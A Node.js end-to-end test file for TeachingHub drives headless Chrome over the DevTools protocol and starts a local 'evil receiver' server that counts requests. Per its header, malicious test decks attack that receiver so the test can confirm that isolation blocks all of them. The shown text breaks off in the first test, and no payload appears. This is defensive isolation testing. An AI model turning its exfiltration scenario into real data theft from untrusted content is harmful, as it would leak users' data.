'use strict';

/**
 * Real Google Chrome / Chromium CDP E2E & Active-Deck Isolation Negative Controls.
 *
 * Uses Node.js >=22 built-in WebSocket + http + node:test (zero npm dependencies) to drive
 * a real Chrome browser against:
 *   1. `teachinghub serve --demo` full E2E flow (Calendar, Search, Recent, Ops/QA, Projection).
 *   2. Synthetic malicious HTML decks attacking a real local simulated external HTTP receiver
 *      on an independent port (`evilPort`), verifying strictly 0 HTTP requests received.
 */

const test = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const http = require('node:http');
const os = require('node:os');
const path = require('node:path');
const childProcess = require('node:child_process');

const REPO_ROOT = path.resolve(__dirname, '..');

function isHostedCiEnv(env = process.env) {
  return Boolean(
    env &&
    env.GITHUB_ACTIONS === 'true' &&
    env.RUNNER_ENVIRONMENT === 'github-hosted'
  );
}

function getPlatformChromeCandidates(platform = process.platform) {
  if (platform === 'darwin') {
    return [
      '/Applications/Google Chrome.app/Contents/MacOS/Google Chrome',
      '/Applications/Chromium.app/Contents/MacOS/Chromium'
    ];
  }
  if (platform === 'linux') {
    return [
      '/usr/bin/google-chrome',
      '/usr/bin/google-chrome-stable',
      '/usr/bin/chromium',
      '/usr/bin/chromium-browser'
    ];
  }
  if (platform === 'win32') {
    return [
      'C:\\Program Files\\Google\\Chrome\\Application\\chrome.exe',
      'C:\\Program Files (x86)\\Google\\Chrome\\Application\\chrome.exe'
    ];
  }
  return [];
}

function validateExecutableFile(candidate, platform = process.platform) {
  if (typeof candidate !== 'string' || !candidate.trim()) {
    return { ok: false, reason: 'empty_path' };
  }
  let stat;
  try {
    stat = fs.statSync(candidate);
  } catch (err) {
    return { ok: false, reason: err && err.code ? err.code : 'ENOENT' };
  }
  if (!stat.isFile()) {
    return { ok: false, reason: 'not_a_file' };
  }
  if (platform !== 'win32') {
    try {
      fs.accessSync(candidate, fs.constants.X_OK);
    } catch (err) {
      return { ok: false, reason: err && err.code ? err.code : 'EACCES' };
    }
  }
  return { ok: true, path: candidate };
}

function resolveChromeBinary({
  explicitBin = undefined,
  env = process.env,
  platform = process.platform,
  validateBin = validateExecutableFile
} = {}) {
  const hasExplicitOption = explicitBin !== undefined;
  const hasExplicitEnv = !hasExplicitOption && Boolean(env) && Object.prototype.hasOwnProperty.call(env, 'CHROME_BIN') && env.CHROME_BIN !== undefined;
  if (hasExplicitOption || hasExplicitEnv) {
    const candidate = hasExplicitOption ? explicitBin : env.CHROME_BIN;
    const source = hasExplicitOption ? 'options.chromeBin' : 'CHROME_BIN';
    const check = validateBin(candidate, platform);
    if (!check.ok) {
      const safePath = sanitizeDiagnosticText(String(candidate || ''), { maxChars: 240 }) || '<empty>';
      const err = new Error(
        `Chrome binary validation failed before spawn (phase=resolve_binary, source=${source}, reason=${check.reason}): ${safePath}`
      );
      err.chromeDiagnostics = {
        kind: 'invalid_binary',
        phase: 'resolve_binary',
        source,
        reason: check.reason
      };
      throw err;
    }
    return check.path || candidate;
  }

  // On non-hosted or self-hosted macOS without explicit CHROME_BIN, never auto-launch desktop Chrome.
  if (platform === 'darwin' && !isHostedCiEnv(env)) {
    const err = new Error(
      'NOT_RUN: Refusing to auto-launch desktop Chrome on non-hosted/self-hosted macOS without explicit CHROME_BIN ' +
      '(phase=resolve_binary); set CHROME_BIN to an isolated headless shell binary ' +
      '(only GitHub-hosted runners with GITHUB_ACTIONS=true and RUNNER_ENVIRONMENT=github-hosted keep automatic macOS discovery).'
    );
    err.chromeDiagnostics = {
      kind: 'not_run_no_isolated_browser',
      phase: 'resolve_binary',
      source: 'auto',
      reason: 'unhosted_or_self_hosted_macos_requires_explicit_chrome_bin'
    };
    throw err;
  }

  for (const candidate of getPlatformChromeCandidates(platform)) {
    const check = validateBin(candidate, platform);
    if (check.ok) return check.path || candidate;
  }

  const err = new Error(
    `Google Chrome or Chromium binary must be available for browser E2E (phase=resolve_binary, platform=${platform})`
  );
  err.chromeDiagnostics = {
    kind: 'binary_not_found',
    phase: 'resolve_binary',
    source: 'auto',
    reason: 'not_found'
  };
  throw err;
}

function findChromeBinary(env = process.env, platform = process.platform) {
  try {
    return resolveChromeBinary({ env, platform });
  } catch (_) {
    return null;
  }
}

function sleep(ms) {
  return new Promise((r) => setTimeout(r, ms));
}

async function stopProcess(proc, graceMs = 5000) {
  if (!proc || !proc.pid || proc.exitCode !== null || proc.signalCode !== null) return;
  const exited = new Promise((r) => proc.once('exit', r));
  if (process.platform === 'win32') proc.kill();
  else proc.kill('SIGTERM');
  let timer;
  const timedOut = await Promise.race([
    exited.then(() => false),
    new Promise((r) => { timer = setTimeout(() => r(true), graceMs); })
  ]);
  clearTimeout(timer);
  if (timedOut && proc.exitCode === null && proc.signalCode === null) {
    proc.kill('SIGKILL');
    await exited;
  }
}

function logResource(entry) {
  const logFile = process.env.TEACHINGHUB_E2E_RESOURCE_LOG;
  if (logFile) fs.appendFileSync(logFile, JSON.stringify(entry) + '\n', 'utf8');
}

async function withCleanup(body) {
  const stack = [];
  const register = (fn) => { stack.push(fn); };
  let primary;
  try {
    return await body(register);
  } catch (e) {
    primary = e;
    throw e;
  } finally {
    const errors = [];
    while (stack.length) {
      const fn = stack.pop();
      try {
        await fn();
      } catch (e) {
        errors.push(e);
      }
    }
    if (errors.length && primary === undefined) {
      throw new AggregateError(errors, 'E2E resource cleanup failed');
    }
  }
}

class CDPClient {
  constructor(wsUrl) {
    this.wsUrl = wsUrl;
    this.nextId = 1;
    this.pending = new Map();
    this.listeners = new Map();
    this._closedErr = null;
  }

  _rejectAllPending(err) {
    if (!this._closedErr) this._closedErr = err;
    for (const { reject, timer } of this.pending.values()) {
      if (timer) clearTimeout(timer);
      reject(err);
    }
    this.pending.clear();
  }

  async connect(timeoutMs = 15000) {
    await new Promise((resolve, reject) => {
      let settled = false;
      const ws = new WebSocket(this.wsUrl);
      this.ws = ws;
      const timer = timeoutMs > 0 ? setTimeout(() => {
        if (settled) return;
        settled = true;
        try { ws.close(); } catch (_) {}
        reject(new Error(`CDP WebSocket connect timeout after ${timeoutMs}ms`));
      }, timeoutMs) : null;

      const finishOk = () => {
        if (settled) return;
        settled = true;
        if (timer) clearTimeout(timer);
        ws.addEventListener('close', (evt) => {
          this._rejectAllPending(new Error(`CDP WebSocket closed (code=${evt && evt.code != null ? evt.code : 'unknown'})`));
        });
        ws.addEventListener('error', (evt) => {
          const msg = (evt && evt.message) || (evt && evt.error && evt.error.message) || 'CDP WebSocket error';
          this._rejectAllPending(new Error(msg));
        });
        resolve();
      };

      const finishErr = (err) => {
        if (settled) return;
        settled = true;
        if (timer) clearTimeout(timer);
        try { ws.close(); } catch (_) {}
        reject(err instanceof Error ? err : new Error(String(err)));
      };

      ws.addEventListener('open', finishOk, { once: true });
      ws.addEventListener('error', (evt) => {
        const msg = (evt && evt.message) || (evt && evt.error && evt.error.message) || 'CDP WebSocket connect error';
        finishErr(new Error(msg));
      }, { once: true });
      ws.addEventListener('close', (evt) => {
        finishErr(new Error(`CDP WebSocket closed before open (code=${evt && evt.code != null ? evt.code : 'unknown'})`));
      }, { once: true });
      ws.addEventListener('message', (evt) => {
        const msg = JSON.parse(String(evt.data));
        if (msg.id && this.pending.has(msg.id)) {
          const { resolve: res, reject: rej, timer: reqTimer } = this.pending.get(msg.id);
          this.pending.delete(msg.id);
          if (reqTimer) clearTimeout(reqTimer);
          if (msg.error) rej(new Error(msg.error.message || JSON.stringify(msg.error)));
          else res(msg.result || {});
        } else if (msg.method) {
          const handlers = this.listeners.get(msg.method) || [];
          for (const h of handlers) h(msg.params || {});
        }
      });
    });
  }

  on(method, fn) {
    const arr = this.listeners.get(method) || [];
    arr.push(fn);
    this.listeners.set(method, arr);
  }

  send(method, params = {}, timeoutMs = null) {
    if (!this.ws || this.ws.readyState !== WebSocket.OPEN) {
      return Promise.reject(this._closedErr || new Error(`CDP WebSocket is not open when sending ${method}`));
    }
    const id = this.nextId++;
    return new Promise((resolve, reject) => {
      let timer = null;
      if (Number.isFinite(timeoutMs) && timeoutMs > 0) {
        timer = setTimeout(() => {
          if (!this.pending.has(id)) return;
          this.pending.delete(id);
          reject(new Error(`CDP command ${method} timed out after ${timeoutMs}ms`));
        }, timeoutMs);
      }
      this.pending.set(id, { resolve, reject, timer });
      try {
        this.ws.send(JSON.stringify({ id, method, params }));
      } catch (err) {
        this.pending.delete(id);
        if (timer) clearTimeout(timer);
        reject(err);
      }
    });
  }

  async evaluate(expression) {
    const res = await this.send('Runtime.evaluate', {
      expression,
      awaitPromise: true,
      returnByValue: true
    });
    if (res.exceptionDetails) {
      throw new Error('Runtime evaluation exception: ' + JSON.stringify(res.exceptionDetails));
    }
    return res.result ? res.result.value : undefined;
  }

  async close() {
    if (this.ws && (this.ws.readyState === WebSocket.OPEN || this.ws.readyState === WebSocket.CONNECTING)) {
      this.ws.close();
    }
    this._rejectAllPending(new Error('CDP WebSocket closed by client'));
  }
}

const DEFAULT_CHROME_STARTUP_TIMEOUT_MS = 45000;
const MIN_CHROME_STARTUP_TIMEOUT_MS = 100;
const MAX_CHROME_STARTUP_TIMEOUT_MS = 120000;
const MAX_DIAGNOSTIC_BUFFER_CHARS = 8192;
const MAX_DIAGNOSTIC_EXCERPT_CHARS = 2000;

function parseChromeStartupTimeoutMs(raw) {
  if (raw === undefined || raw === null || raw === '') return DEFAULT_CHROME_STARTUP_TIMEOUT_MS;
  const parsed = Number(raw);
  if (!Number.isFinite(parsed) || parsed < MIN_CHROME_STARTUP_TIMEOUT_MS || parsed > MAX_CHROME_STARTUP_TIMEOUT_MS) {
    return DEFAULT_CHROME_STARTUP_TIMEOUT_MS;
  }
  return Math.floor(parsed);
}

function buildChromeArgs(userDataDir, platform = process.platform) {
  const chromeArgs = [
    '--headless=new',
    '--remote-debugging-port=0',
    '--no-first-run',
    '--no-default-browser-check',
    '--disable-gpu',
    '--disable-extensions',
    '--disable-background-networking',
    '--disable-default-apps',
    '--disable-sync',
    '--disable-component-update',
    '--metrics-recording-only',
    '--mute-audio',
    '--no-service-autorun',
    '--use-mock-keychain',
    `--user-data-dir=${userDataDir}`,
    'about:blank'
  ];
  if (platform === 'linux') {
    // Keep Chromium's native sandbox enabled; avoid D-Bus keyring stalls on headless Linux CI.
    chromeArgs.unshift('--disable-dev-shm-usage', '--password-store=basic');
  }
  return chromeArgs;
}

function appendBounded(current, chunk, maxChars = MAX_DIAGNOSTIC_BUFFER_CHARS) {
  const next = current + chunk;
  if (next.length <= maxChars) return next;
  return next.slice(next.length - maxChars);
}

function extractDevToolsWsUrlFromStderr(text) {
  const m = text.match(/DevTools listening on (ws:\/\/[^\r\n\s]+)[\r\n]/);
  return m ? m[1] : null;
}

function readDevToolsActivePort(userDataDir) {
  const activePortFile = path.join(userDataDir, 'DevToolsActivePort');
  let raw;
  try {
    raw = fs.readFileSync(activePortFile, 'utf8');
  } catch (_) {
    return null;
  }
  if (!raw.includes('\n')) return null;
  const lines = raw.split(/\r?\n/).map((line) => line.trim()).filter(Boolean);
  if (lines.length < 2) return null;
  if (!/^\d{1,5}$/.test(lines[0])) return null;
  const port = Number(lines[0]);
  if (port < 1 || port > 65535) return null;
  const wsPath = lines[1];
  if (!wsPath.startsWith('/')) return null;
  // Require trailing newline or a complete /devtools/browser/<id> path to avoid half-written reads.
  if (!raw.endsWith('\n') && !raw.endsWith('\r') && !/^\/devtools\/browser\/[^\s]+$/.test(wsPath)) {
    return null;
  }
  return `ws://127.0.0.1:${port}${wsPath}`;
}

function sanitizeDiagnosticText(text, { userDataDir = null, maxChars = MAX_DIAGNOSTIC_EXCERPT_CHARS } = {}) {
  let out = String(text || '');
  const replacements = [];
  if (userDataDir) {
    replacements.push([userDataDir, '<user-data-dir>']);
    try {
      const realUserDataDir = fs.realpathSync(userDataDir);
      if (realUserDataDir && realUserDataDir !== userDataDir) {
        replacements.push([realUserDataDir, '<user-data-dir>']);
      }
    } catch (_) {}
  }
  try {
    const homeDir = os.homedir();
    if (homeDir && homeDir.length > 1) {
      replacements.push([homeDir, '<home>']);
    }
  } catch (_) {}
  for (const [needle, token] of replacements) {
    if (needle) out = out.split(needle).join(token);
  }
  out = out.replace(/(^|[^A-Za-z0-9_])\/(?:Users|home)\/[^/\s:'"]+\//g, '$1<home>/');
  out = out.replace(/[A-Za-z]:\\(?:Users|Documents and Settings)\\[^\\\s:'"]+\\/g, '<home>\\');
  out = out.trim();
  if (out.length > maxChars) {
    const omitted = out.length - maxChars;
    out = `...[truncated ${omitted} chars]...\n` + out.slice(out.length - maxChars);
  }
  return out;
}

function formatChromeTimings(timings) {
  return [
    `spawn=${timings.spawnMs}ms`,
    `endpoint=${timings.endpointMs !== null ? `${timings.endpointMs}ms(${timings.endpointSource})` : 'none'}`,
    `targets=${timings.targetsMs !== null ? `${timings.targetsMs}ms` : 'none'}`,
    `cdp=${timings.cdpConnectedMs !== null ? `${timings.cdpConnectedMs}ms` : 'none'}`
  ].join(' ');
}

async function fetchJsonWithTimeout(url, timeoutMs, externalAbortSignal) {
  const controller = new AbortController();
  const onExternalAbort = () => controller.abort();
  if (externalAbortSignal) {
    if (externalAbortSignal.aborted) controller.abort();
    else externalAbortSignal.addEventListener('abort', onExternalAbort, { once: true });
  }
  const timer = setTimeout(() => controller.abort(), Math.max(50, timeoutMs));
  try {
    const res = await fetch(url, { signal: controller.signal });
    if (!res.ok) {
      throw new Error(`HTTP ${res.status}`);
    }
    return await res.json();
  } finally {
    clearTimeout(timer);
    if (externalAbortSignal) {
      externalAbortSignal.removeEventListener('abort', onExternalAbort);
    }
  }
}

async function launchChrome(options = {}) {
  const platform = options.platform || process.platform;
  const chromeBin = resolveChromeBinary({
    explicitBin: options.chromeBin,
    env: process.env,
    platform
  });
  const startupTimeoutMs = options.startupTimeoutMs !== undefined
    ? parseChromeStartupTimeoutMs(options.startupTimeoutMs)
    : parseChromeStartupTimeoutMs(process.env.TEACHINGHUB_CHROME_STARTUP_TIMEOUT_MS);
  const pollIntervalMs = Number.isFinite(options.pollIntervalMs) && options.pollIntervalMs >= 10
    ? Math.floor(options.pollIntervalMs)
    : 100;
  const stopGraceMs = Number.isFinite(options.stopGraceMs) && options.stopGraceMs >= 50
    ? Math.floor(options.stopGraceMs)
    : 5000;
  const argsPrefix = Array.isArray(options.argsPrefix) ? options.argsPrefix : [];

  const userDataDir = fs.mkdtempSync(path.join(os.tmpdir(), 'teachinghub-chrome-'));
  logResource({ kind: 'tmpdir', path: userDataDir });
  const chromeArgs = [...argsPrefix, ...buildChromeArgs(userDataDir, platform)];

  const startedAt = Date.now();
  const deadline = startedAt + startupTimeoutMs;
  const timings = {
    spawnMs: 0,
    endpointMs: null,
    endpointSource: null,
    targetsMs: null,
    cdpConnectedMs: null,
    exitedMs: null,
    exitCode: null,
    exitSignal: null,
    cleanupMs: null
  };

  let proc;
  try {
    proc = childProcess.spawn(chromeBin, chromeArgs, { stdio: ['ignore', 'pipe', 'pipe'] });
  } catch (err) {
    try {
      fs.rmSync(userDataDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    } catch (_) {}
    const wrapped = new Error(
      `Chrome launch failed to spawn (phase=spawn, code=${err && err.code ? err.code : 'unknown'}): ` +
      sanitizeDiagnosticText(err && err.message ? err.message : String(err), { userDataDir })
    );
    wrapped.chromeDiagnostics = { kind: 'spawn_error', phase: 'spawn', timings };
    throw wrapped;
  }

  if (Number.isInteger(proc.pid)) {
    logResource({ kind: 'chrome', pid: proc.pid });
  }

  let phase = 'wait_endpoint';
  let stderrBuf = '';
  let stdoutBuf = '';
  let spawnErr = null;
  let exitInfo = null;
  let stdioClosed = false;
  const exitAbort = new AbortController();
  const exitWaiters = new Set();
  const closeWaiters = new Set();

  const notifyExitWaiters = () => {
    exitAbort.abort();
    for (const fn of exitWaiters) fn();
    exitWaiters.clear();
  };

  const onStdoutData = (chunk) => {
    stdoutBuf = appendBounded(stdoutBuf, chunk.toString('utf8'));
  };
  const onStderrData = (chunk) => {
    stderrBuf = appendBounded(stderrBuf, chunk.toString('utf8'));
  };
  const onProcError = (err) => {
    if (!spawnErr) spawnErr = err;
    notifyExitWaiters();
  };
  const onProcExit = (code, signal) => {
    if (!exitInfo) {
      exitInfo = { code, signal };
      timings.exitedMs = Date.now() - startedAt;
      timings.exitCode = code;
      timings.exitSignal = signal;
    }
    notifyExitWaiters();
  };
  const onProcClose = () => {
    stdioClosed = true;
    for (const fn of closeWaiters) fn();
    closeWaiters.clear();
  };

  if (proc.stdout) proc.stdout.on('data', onStdoutData);
  if (proc.stderr) proc.stderr.on('data', onStderrData);
  proc.once('error', onProcError);
  proc.once('exit', onProcExit);
  proc.once('close', onProcClose);

  const waitForStdioDrain = async (capMs = 250) => {
    if (stdioClosed) return;
    await new Promise((resolve) => {
      const done = () => {
        clearTimeout(t);
        closeWaiters.delete(done);
        resolve();
      };
      const t = setTimeout(done, capMs);
      closeWaiters.add(done);
    });
  };

  const sleepInterruptible = (ms) => {
    if (ms <= 0 || exitInfo || spawnErr) return Promise.resolve();
    return new Promise((resolve) => {
      const done = () => {
        clearTimeout(t);
        exitWaiters.delete(done);
        resolve();
      };
      const t = setTimeout(done, ms);
      exitWaiters.add(done);
    });
  };

  const raceWithExit = (promise) => {
    if (spawnErr || exitInfo) {
      return Promise.reject(new Error('__chrome_exited__'));
    }
    let onExit;
    const exitPromise = new Promise((_, reject) => {
      onExit = () => reject(new Error('__chrome_exited__'));
      exitWaiters.add(onExit);
    });
    return Promise.race([promise, exitPromise]).finally(() => {
      if (onExit) exitWaiters.delete(onExit);
    });
  };

  const buildDiagnosticTail = () => {
    const parts = [];
    const errTail = sanitizeDiagnosticText(stderrBuf, { userDataDir });
    const outTail = sanitizeDiagnosticText(stdoutBuf, { userDataDir, maxChars: 600 });
    if (errTail) parts.push(`stderr=${errTail}`);
    if (outTail) parts.push(`stdout=${outTail}`);
    return parts.length ? parts.join(' | ') : '(no stdio output)';
  };

  const makeFailure = async (kind, detail) => {
    if (exitInfo) await waitForStdioDrain(250);
    const elapsedMs = Date.now() - startedAt;
    const timingStr = formatChromeTimings(timings);
    const diagTail = buildDiagnosticTail();
    let msg;
    if (kind === 'spawn_error') {
      const code = spawnErr && spawnErr.code ? spawnErr.code : 'unknown';
      const errMsg = sanitizeDiagnosticText(spawnErr && spawnErr.message ? spawnErr.message : detail || '', { userDataDir });
      msg = `Chrome launch failed to spawn (phase=spawn, code=${code}, elapsedMs=${elapsedMs}): ${errMsg}`;
    } else if (kind === 'premature_exit') {
      msg = `Chrome exited prematurely (code=${exitInfo ? exitInfo.code : 'unknown'}, signal=${exitInfo ? exitInfo.signal : 'unknown'}, phase=${phase}, elapsedMs=${elapsedMs}, ${timingStr}): ${diagTail}`;
    } else if (kind === 'timeout') {
      const extra = detail ? ` last=${detail}` : '';
      msg = `Chrome CDP startup timeout after ${elapsedMs}ms (limitMs=${startupTimeoutMs}, phase=${phase}, ${timingStr}${extra}): ${diagTail}`;
    } else {
      msg = `Chrome CDP startup failed (phase=${phase}, elapsedMs=${elapsedMs}, ${timingStr}, detail=${detail}): ${diagTail}`;
    }
    const err = new Error(msg);
    err.chromeDiagnostics = {
      kind,
      phase,
      elapsedMs,
      startupTimeoutMs,
      timings: { ...timings }
    };
    return err;
  };

  let client;
  let debugPort;
  let debugHost;
  try {
    // Stage 1: Wait for DevTools WebSocket URL via newline-terminated stderr OR DevToolsActivePort file.
    const wsBrowserUrl = await new Promise((resolve, reject) => {
      let settled = false;
      let pollTimer = null;
      let deadlineTimer = null;

      const finish = (fn, val) => {
        if (settled) return;
        settled = true;
        if (pollTimer) clearInterval(pollTimer);
        if (deadlineTimer) clearTimeout(deadlineTimer);
        if (proc.stderr) proc.stderr.off('data', checkStderr);
        exitWaiters.delete(onExitOrErr);
        fn(val);
      };

      const checkStderr = () => {
        const found = extractDevToolsWsUrlFromStderr(stderrBuf);
        if (found) {
          timings.endpointMs = Date.now() - startedAt;
          timings.endpointSource = 'stderr';
          finish(resolve, found);
        }
      };

      const checkActivePort = () => {
        const found = readDevToolsActivePort(userDataDir);
        if (found) {
          timings.endpointMs = Date.now() - startedAt;
          timings.endpointSource = 'devtools-active-port';
          finish(resolve, found);
        }
      };

      const onExitOrErr = () => {
        finish(reject, new Error('__chrome_exited__'));
      };

      if (spawnErr || exitInfo) {
        onExitOrErr();
        return;
      }

      if (proc.stderr) proc.stderr.on('data', checkStderr);
      exitWaiters.add(onExitOrErr);
      // Check immediately in case data/file arrived before listeners registered.
      checkStderr();
      if (!settled) checkActivePort();
      if (!settled) {
        pollTimer = setInterval(checkActivePort, pollIntervalMs);
        deadlineTimer = setTimeout(() => {
          finish(reject, new Error('__chrome_timeout__'));
        }, Math.max(1, deadline - Date.now()));
      }
    }).catch(async (err) => {
      if (spawnErr) throw await makeFailure('spawn_error');
      if (exitInfo) throw await makeFailure('premature_exit');
      if (err && err.message === '__chrome_timeout__') {
        throw await makeFailure('timeout', 'endpoint_not_ready');
      }
      throw err;
    });

    const parsedWs = new URL(wsBrowserUrl);
    debugPort = parsedWs.port;
    debugHost = parsedWs.host;

    // Stage 2: Poll /json/list within remaining deadline until an attachable page target appears.
    phase = 'wait_page_target';
    let pageTarget = null;
    let lastTargetDiag = 'no_attempt';
    while (!pageTarget) {
      if (spawnErr) throw await makeFailure('spawn_error');
      if (exitInfo) throw await makeFailure('premature_exit');
      const remaining = deadline - Date.now();
      if (remaining <= 0) {
        throw await makeFailure('timeout', lastTargetDiag);
      }
      try {
        const targets = await fetchJsonWithTimeout(
          `http://${debugHost}/json/list`,
          Math.min(2000, remaining),
          exitAbort.signal
        );
        if (Array.isArray(targets)) {
          const candidate = targets.find((t) => t && t.type === 'page' && t.webSocketDebuggerUrl);
          if (candidate) {
            pageTarget = candidate;
            timings.targetsMs = Date.now() - startedAt;
            break;
          }
          lastTargetDiag = `targets=${targets.length},no_page_target`;
        } else {
          lastTargetDiag = 'non_array_targets_response';
        }
      } catch (err) {
        if (spawnErr) throw await makeFailure('spawn_error');
        if (exitInfo) throw await makeFailure('premature_exit');
        lastTargetDiag = sanitizeDiagnosticText(err && err.message ? err.message : String(err), { userDataDir, maxChars: 200 });
      }
      const afterRemaining = deadline - Date.now();
      if (afterRemaining <= 0) {
        throw await makeFailure('timeout', lastTargetDiag);
      }
      await sleepInterruptible(Math.min(pollIntervalMs, afterRemaining));
    }

    // Stage 3: Connect CDP WebSocket and enable required domains within remaining deadline.
    phase = 'cdp_connect';
    const connectRemaining = deadline - Date.now();
    if (connectRemaining <= 0) {
      throw await makeFailure('timeout', 'deadline_before_cdp_connect');
    }
    client = new CDPClient(pageTarget.webSocketDebuggerUrl);
    try {
      await raceWithExit(client.connect(connectRemaining));
      for (const method of ['Page.enable', 'Runtime.enable', 'Log.enable']) {
        const cmdRemaining = deadline - Date.now();
        if (cmdRemaining <= 0) {
          throw new Error('__chrome_timeout__');
        }
        await raceWithExit(client.send(method, {}, cmdRemaining));
      }
      timings.cdpConnectedMs = Date.now() - startedAt;
      phase = 'ready';
    } catch (err) {
      if (spawnErr) throw await makeFailure('spawn_error');
      if (exitInfo) throw await makeFailure('premature_exit');
      if (err && (err.message === '__chrome_timeout__' || /timed? ?out/i.test(err.message))) {
        throw await makeFailure('timeout', sanitizeDiagnosticText(err.message, { userDataDir, maxChars: 200 }));
      }
      // Give SIGCHLD a brief window so a browser crash that dropped the socket first
      // is classified as premature_exit rather than a generic cdp_error.
      await sleepInterruptible(100);
      if (exitInfo) throw await makeFailure('premature_exit');
      throw await makeFailure('cdp_error', sanitizeDiagnosticText(err && err.message ? err.message : String(err), { userDataDir, maxChars: 300 }));
    }
  } catch (e) {
    const tCleanup = Date.now();
    if (proc.stdout) proc.stdout.off('data', onStdoutData);
    if (proc.stderr) proc.stderr.off('data', onStderrData);
    proc.off('error', onProcError);
    proc.off('exit', onProcExit);
    proc.off('close', onProcClose);
    if (proc.stdout) proc.stdout.resume();
    if (proc.stderr) proc.stderr.resume();
    try {
      if (client) await client.close();
    } catch (_) {}
    await stopProcess(proc, stopGraceMs);
    try {
      fs.rmSync(userDataDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
    } catch (_) {}
    timings.cleanupMs = Date.now() - tCleanup;
    if (e && e.chromeDiagnostics) {
      e.chromeDiagnostics.timings = { ...timings };
    }
    if (typeof options.onTiming === 'function') {
      options.onTiming({ ok: false, phase, timings: { ...timings } });
    }
    if (process.env.TEACHINGHUB_E2E_TRACE === '1') {
      process.stderr.write(`[chrome-launch] fail phase=${phase} ${formatChromeTimings(timings)} cleanup=${timings.cleanupMs}ms\n`);
    }
    throw e;
  }

  // Startup succeeded: release startup diagnostic buffers while keeping stdio pipes drained.
  if (proc.stdout) {
    proc.stdout.off('data', onStdoutData);
    proc.stdout.resume();
  }
  if (proc.stderr) {
    proc.stderr.off('data', onStderrData);
    proc.stderr.resume();
  }
  proc.off('error', onProcError);
  proc.off('exit', onProcExit);
  proc.off('close', onProcClose);
  stderrBuf = '';
  stdoutBuf = '';

  if (typeof options.onTiming === 'function') {
    options.onTiming({ ok: true, phase: 'ready', timings: { ...timings } });
  }
  if (process.env.TEACHINGHUB_E2E_TRACE === '1') {
    process.stderr.write(`[chrome-launch] ok bin=${path.basename(chromeBin)} ${formatChromeTimings(timings)}\n`);
  }

  let stopped = false;
  return {
    client,
    debugPort,
    timings: { ...timings },
    async openSecondTab() {
      const created = await client.send('Target.createTarget', { url: 'about:blank' });
      const allTargets = await fetchJsonWithTimeout(`http://${debugHost}/json/list`, 10000);
      const tab2Target = allTargets.find((t) => t.id === created.targetId);
      assert.ok(tab2Target && tab2Target.webSocketDebuggerUrl, 'No second Chrome tab target found');
      const client2 = new CDPClient(tab2Target.webSocketDebuggerUrl);
      await client2.connect(10000);
      await client2.send('Page.enable', {}, 10000);
      await client2.send('Runtime.enable', {}, 10000);
      await client2.send('Log.enable', {}, 10000);
      return client2;
    },
    async stop() {
      if (stopped) return;
      stopped = true;
      const tCleanup = Date.now();
      try {
        await client.send('Page.navigate', { url: 'about:blank' }, 2000);
      } catch (_) {}
      try {
        await client.close();
      } catch (_) {}
      await stopProcess(proc, stopGraceMs);
      try {
        fs.rmSync(userDataDir, { recursive: true, force: true, maxRetries: 5, retryDelay: 100 });
      } catch (_) {}
      const cleanupMs = Date.now() - tCleanup;
      if (process.env.TEACHINGHUB_E2E_TRACE === '1') {
        process.stderr.write(`[chrome-stop] cleanup=${cleanupMs}ms\n`);
      }
    }
  };
}

async function startTeachingHub(args) {
  const pythonBin = process.env.PYTHON_BIN || (process.platform === 'win32' ? 'python' : 'python3');
  const proc = childProcess.spawn(pythonBin, ['-B', '-m', 'teachinghub', ...args], {
    env: { ...process.env, PYTHONPATH: REPO_ROOT },
    stdio: ['ignore', 'pipe', 'pipe']
  });
  let hubPort;
  let stagePort;
  let banner;
  try {
    let outBuf = '';
    let errBuf = '';
    banner = await new Promise((resolve, reject) => {
      const timer = setTimeout(() => {
        reject(new Error(`TeachingHub startup timeout: ${outBuf} ${errBuf}`));
      }, 10000);
      proc.stdout.on('data', (chunk) => {
        outBuf += chunk.toString('utf8');
        if (outBuf.includes('\n')) {
          clearTimeout(timer);
          resolve(outBuf.split('\n')[0]);
        }
      });
      proc.stderr.on('data', (chunk) => {
        errBuf += chunk.toString('utf8');
      });
      proc.once('error', (err) => {
        clearTimeout(timer);
        reject(err);
      });
      proc.once('exit', (code) => {
        clearTimeout(timer);
        reject(new Error(`TeachingHub exited (${code}): ${errBuf}`));
      });
    });

    const hubMatch = banner.match(/http:\/\/127\.0\.0\.1:(\d+)\//);
    const stageMatch = banner.match(/stage=http:\/\/127\.0\.0\.1:(\d+)\//);
    assert.ok(hubMatch, `Cannot parse hub port from banner: ${banner}`);
    hubPort = Number(hubMatch[1]);
    stagePort = stageMatch ? Number(stageMatch[1]) : null;
  } catch (e) {
    await stopProcess(proc);
    throw e;
  }
  logResource({ kind: 'hub', pid: proc.pid, hubPort, stagePort });
  return {
    hubPort,
    stagePort,
    banner,
    async stop() {
      await stopProcess(proc);
    }
  };
}

function startEvilReceiver() {
  const requests = [];
  const server = http.createServer((req, res) => {
    requests.push({ method: req.method, url: req.url, headers: req.headers });
    res.writeHead(200, { 'Content-Type': 'text/plain' });
    res.end('evil-receiver-hit\n');
  });
  let closed = false;
  return new Promise((resolve) => {
    server.listen(0, '127.0.0.1', () => {
      const port = server.address().port;
      logResource({ kind: 'evil', port });
      resolve({
        port,
        requests,
        stop: () => {
          if (closed) return Promise.resolve();
          closed = true;
          return new Promise((r) => {
            if (typeof server.closeAllConnections === 'function') {
              server.closeAllConnections();
            }
            server.close(() => r());
          });
        }
      });
    });
  });
}

async function navigateAndWait(client, url) {
  const loadDone = new Promise((resolve) => {
    client.on('Page.loadEventFired', resolve);
  });
  await client.send('Page.navigate', { url });
  await loadDone;
  await sleep(350);
}

if (process.env.TEACHINGHUB_E2E_LIB_ONLY !== '1') {
test('Real Chrome E2E: serve --demo console & projection shell render with 0 errors', async () => {
  await withCleanup(async (register) => {
    const hub = await startTeachingHub(['serve', '--demo', '--port', '0']);
    register(() => hub.stop());
    const chrome = await launchChrome();
    register(() => chrome.stop());
    const pageErrors = [];
    chrome.client.on('Runtime.exceptionThrown', (p) => pageErrors.push(JSON.stringify(p)));
    chrome.client.on('Log.entryAdded', (p) => {
      if (p.entry && p.entry.level === 'error') pageErrors.push(JSON.stringify(p.entry));
    });

    // Smoke-check the newly ported TeachingHub shell & calendar at "/".
    await navigateAndWait(chrome.client, `http://127.0.0.1:${hub.hubPort}/`);
    const shellState = await chrome.client.evaluate(`(async () => {
      for (let i = 0; i < 30; i++) {
        if (document.querySelectorAll('#view .grp').length > 0) break;
        await new Promise(r => setTimeout(r, 100));
      }
